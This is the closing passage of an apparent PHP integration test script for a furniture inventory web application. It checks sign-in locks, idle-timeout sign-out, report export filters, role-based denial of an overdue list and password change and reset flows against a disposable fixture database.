        [, $acc] = $a->req('accounts'); ok(str_contains($acc, 'Locked 1 min'), 'lock not shown on accounts page');
        $t = $a->csrf('accounts'); [, $acc] = $a->req('accounts', ['csrf' => $t, 'do' => 'unlock', 'id' => 6]);
        ok(str_contains($acc, 'Sign-in lock cleared'));
        ok(str_contains($s->login('tariq@furnitureco.example', 'Clerk123!'), 'Clerk workspace'), 'should sign in after the lock is cleared');
    });
    check('HT-11', 'DEF-03: the Administrator sets the idle limit; values outside 5-480 minutes are refused', function () use ($session) {
        $a = $session(); $a->login('leila@furnitureco.example', 'Admin123!');
        [, $p] = $a->req('settings'); ok(str_contains($p, 'name="idle_timeout_minutes"') && str_contains($p, 'value="30"'));
        $base = ['business_name' => 'Furniture Co.', 'report_time_zone' => 'Asia/Amman', 'review_age_days' => '2'];
        foreach (['2', '999', 'x'] as $bad) {
            $t = $a->csrf('settings'); [, $p] = $a->req('settings', $base + ['csrf' => $t, 'idle_timeout_minutes' => $bad]);
            ok(str_contains($p, 'between 5 and 480'), "value $bad not refused");
        }
        $t = $a->csrf('settings'); $a->req('settings', $base + ['csrf' => $t, 'idle_timeout_minutes' => '15']);
        ok(Database::value("SELECT setting_value FROM application_settings WHERE setting_name='idle_timeout_minutes'") === '15');
        ok((bool)Database::value("SELECT 1 FROM audit_records WHERE action='Change setting' AND details='idle_timeout_minutes: 30 to 15'"));
    });
    check('HT-12', 'DEF-03: after the idle limit the next request is signed out and the sign-in page says why', function () use ($session) {
        Database::run("UPDATE application_settings SET setting_value='1' WHERE setting_name='idle_timeout_minutes'"); // 1 minute, test only
        $s = $session(); $s->login('samir@furnitureco.example', 'Clerk123!');
        [, $b] = $s->req('dashboard'); ok(str_contains($b, 'Clerk workspace'));
        // Make the session look 2 minutes idle by rewinding last_seen in the session file;
        // if the file cannot be reached (server uses another session folder), really wait.
        preg_match('/PHPSESSID\s+(\S+)/', (string)file_get_contents($s->jar), $m);
        $file = rtrim((string)(session_save_path() ?: sys_get_temp_dir()), '/\\') . DIRECTORY_SEPARATOR . 'sess_' . ($m[1] ?? 'none');
        if (is_file($file) && is_writable($file)) {
            file_put_contents($file, preg_replace('/last_seen\|i:(\d+);/', 'last_seen|i:' . (time() - 120) . ';', (string)file_get_contents($file)));
        } else {
            echo "      (session file not reachable at $file, waiting 65 seconds)\n"; sleep(65);
        }
        [, $b] = $s->req('receive');
        ok(str_contains($b, 'Sign in') && str_contains($b, 'no activity for 1 minute.') && !str_contains($b, 'Please sign in to continue'), 'not signed out with the idle message');
        [, $b] = $s->req('dashboard'); ok(!str_contains($b, 'Clerk workspace'), 'old session still works');
        ok((bool)Database::value("SELECT 1 FROM audit_records WHERE user_id=7 AND action='Sign out' AND details LIKE 'Signed out automatically%'"));
        Database::run("UPDATE application_settings SET setting_value='30' WHERE setting_name='idle_timeout_minutes'");
    });
    check('HT-13', 'DEF-06: Download CSV and Save as PDF use the filters on screen, even before Generate report is pressed', function () use ($session) {
        $s = $session(); $s->login('rana@furnitureco.example', 'Manager123!');
        // Submit the filter form the way a browser does: every field as it is now on screen, plus the button pressed.
        $submit = function (string $page, array $changed, string $button) use ($s): array {
            [, $html] = $s->req($page);
            $doc = new DOMDocument(); @$doc->loadHTML($html); $xp = new DOMXPath($doc);
            $form = $xp->query('//form[contains(@class,"filters")]')->item(0); ok($form !== null, 'no filter form');
            ok($xp->query('.//a[contains(@href,"export=")]', $form)->length === 0 && $xp->query('//a[contains(@href,"export=")]')->length === 0, 'export is still a fixed link');
            $fields = [];
            foreach ($xp->query('.//input[@name]', $form) as $i) $fields[$i->getAttribute('name')] = $i->getAttribute('value');
            foreach ($xp->query('.//select[@name]', $form) as $sel) {
                $opt = $xp->query('.//option[@selected]', $sel)->item(0) ?? $xp->query('.//option', $sel)->item(0);
                $fields[$sel->getAttribute('name')] = $opt ? ($opt->hasAttribute('value') ? $opt->getAttribute('value') : $opt->textContent) : '';
            }
            $btn = $xp->query('.//button[@type="submit" and @name="export" and normalize-space(.)="' . $button . '"]', $form)->item(0);
            ok($btn !== null, "no \"$button\" button in the filter form");
            foreach (array_keys($changed) as $k) ok(array_key_exists($k, $fields), "no $k field on $page");
            $q = array_merge($fields, $changed, ['export' => $btn->getAttribute('value')]);
            unset($q['page']);
            return $s->req($page, null, $q);
        };
        [, $csv] = $submit('report_movements', ['type' => 'Outgoing'], 'Download CSV');
        $n = (int)Database::value("SELECT COUNT(*) FROM stock_movements WHERE movement_type='Outgoing'");
        ok(str_contains($csv, 'Filters: type Outgoing') && str_contains($csv, "Rows: $n"), 'movement CSV ignored the unapplied type filter');
        [, $csv] = $submit('reports', ['q' => 'Oak'], 'Download CSV');
        $m = count(ReportService::current(['q' => 'Oak']));
        ok(str_contains($csv, 'Filters: search ""Oak""') && str_contains($csv, "Rows: $m") && $m > 0, 'current-stock CSV ignored the unapplied search');
        [, $pdf] = $submit('report_low', ['category' => '1'], 'Save as PDF');
        $cat = (string)Database::value('SELECT category_name FROM categories WHERE category_id = 1');
         ok(str_starts_with($pdf, '%PDF-') && str_contains($pdf, "category $cat"), 'PDF ignored the unapplied category filter');
    });
    check('HT-14', 'F02/F08: the Manager opens the overdue list from the dashboard; Clerk and Administrator are denied (403)', function () use ($session) {
        Database::run("UPDATE adjustment_requests SET submitted_at = ? WHERE request_id = 1", [gmdate('Y-m-d H:i:s', time() - 5 * 86400)]);
        $s = $session(); $s->login('rana@furnitureco.example', 'Manager123!');
        [, $d] = $s->req('dashboard'); ok(str_contains($d, 'See the overdue list') && str_contains($d, 'page=overdue'), 'no link on the dashboard');
        [$code, $p] = $s->req('overdue');
        ok($code === 200 && str_contains($p, 'Write-off #1') && str_contains($p, 'Leather armchair') && str_contains($p, '5 d'), 'item not listed');
        foreach ([['samir@furnitureco.example', 'Clerk123!', 7], ['leila@furnitureco.example', 'Admin123!', 1]] as [$email, $pw, $uid]) {
            $x = $session(); $x->login($email, $pw); [$code] = $x->req('overdue'); ok($code === 403, "$email got $code");
            ok((bool)Database::value("SELECT 1 FROM audit_records WHERE user_id = ? AND outcome = 'Denied' AND action = 'Open overdue'", [$uid]), 'denial not audited');
        }
    });
    resetDb();
    // Each test sets random passwords on the disposable fixture database.
    $setPassword = function (int $id) {
        $password = bin2hex(random_bytes(12));
        Database::run('UPDATE users SET password_hash=? WHERE user_id=?', [password_hash($password, PASSWORD_DEFAULT), $id]);
        return $password;
    };
    check('PW-01', 'Existing data survives the password migration', function () use ($session, $setPassword) {
        $initial = $setPassword(SAMIR);
        Database::pdo()->exec('ALTER TABLE users DROP COLUMN must_change_password, DROP COLUMN password_version');
        $s = $session();
        $s->login(UserModel::find(SAMIR)['email'], $initial);
        ok(str_contains($s->req('dashboard')[1], 'Change password'));
        ok((int)UserModel::find(SAMIR)['must_change_password'] === 0);
    });
    foreach ([LEILA, RANA, SAMIR] as $id) {
        check("PW-SELF-$id", 'Own password change, validation, session expiry and audit', function () use ($session, $setPassword, $id) {
            $initial = $setPassword($id);
            $new = bin2hex(random_bytes(12));
            $email = UserModel::find($id)['email'];
            $s = $session();
            $other = $session();
            $s->login($email, $initial);
            $other->login($email, $initial);
            $form = ['csrf' => $s->csrf('change_password'), 'current_password' => $initial,
                     'new_password' => $new, 'confirm_password' => $new];
            ok($s->req('change_password', ['csrf' => ''] + $form)[0] === 400);
            foreach ([['current_password' => 'incorrect'], ['confirm_password' => 'different'],
                      ['new_password' => 'short', 'confirm_password' => 'short'],
                      ['new_password' => $initial, 'confirm_password' => $initial]] as $bad) {
                $s->req('change_password', $bad + $form);
                ok(password_verify($initial, UserModel::find($id)['password_hash']));
            }
            ok(str_contains($s->req('change_password', $form)[1], 'Password changed.'));
            ok(password_verify($new, UserModel::find($id)['password_hash']));
            ok(str_contains($other->req('dashboard')[1], 'Sign in'));
            $events = Database::all("SELECT outcome, details FROM audit_records WHERE user_id=? AND action='Change password'", [$id]);
            ok(array_column($events, 'outcome') !== [] && count($events) === 5);
            ok(count(array_filter($events, fn($r) => $r['outcome'] === 'Denied')) === 4);
            ok(!str_contains(json_encode($events), $initial) && !str_contains(json_encode($events), $new));
        });
    }
    check('PW-RESET', 'Temporary password blocks pages and writes until changed, with sign-out allowed', function () use ($session, $setPassword) {
        $admin = $session();
        $admin->login(UserModel::find(LEILA)['email'], $setPassword(LEILA));
        $old = $setPassword(SAMIR);
        $clerk = UserModel::find(SAMIR);
        $s = $session();
        $s->login($clerk['email'], $old);
        $temp = bin2hex(random_bytes(12));
        $admin->req('user_edit', ['csrf' => $admin->csrf(), 'password' => $temp, 'role_id' => $clerk['role_id'],
            'full_name' => $clerk['full_name'], 'email' => $clerk['email'], 'account_status' => 'Active'], ['id' => SAMIR]);
        ok(str_contains($s->req('dashboard')[1], 'Sign in'), 'old session still active');
        ok(str_contains($s->login($clerk['email'], $old), 'not correct'));
        ok(str_contains($s->login($clerk['email'], $temp), 'Replace your temporary password'));
        ok(str_contains($s->req('products')[1], 'Replace your temporary password'));
        $before = movements();
        $result = $s->req('receive', ['csrf' => $s->csrf(), 'product_id' => OAK, 'quantity' => 1, 'date' => localNow(), 'reference' => 'test']);
        ok(str_contains($result[1], 'Replace your temporary password') && movements() === $before);
        ok(str_contains($s->req('signout', ['csrf' => $s->csrf()])[1], 'Sign in'));
        $s->login($clerk['email'], $temp);
        $new = bin2hex(random_bytes(12));
        $s->req('change_password', ['csrf' => $s->csrf(), 'current_password' => $temp, 'new_password' => $new, 'confirm_password' => $new]);
        ok((int)UserModel::find(SAMIR)['must_change_password'] === 0);
        ok(str_contains($session()->login($clerk['email'], $temp), 'not correct'));
        ok(str_contains($session()->login($clerk['email'], $new), 'Change password'));
    });
}

resetDb();
echo "\n$pass passed, $fail failed. The database was reloaded from schema.sql.\n";
exit($fail ? 1 : 0);
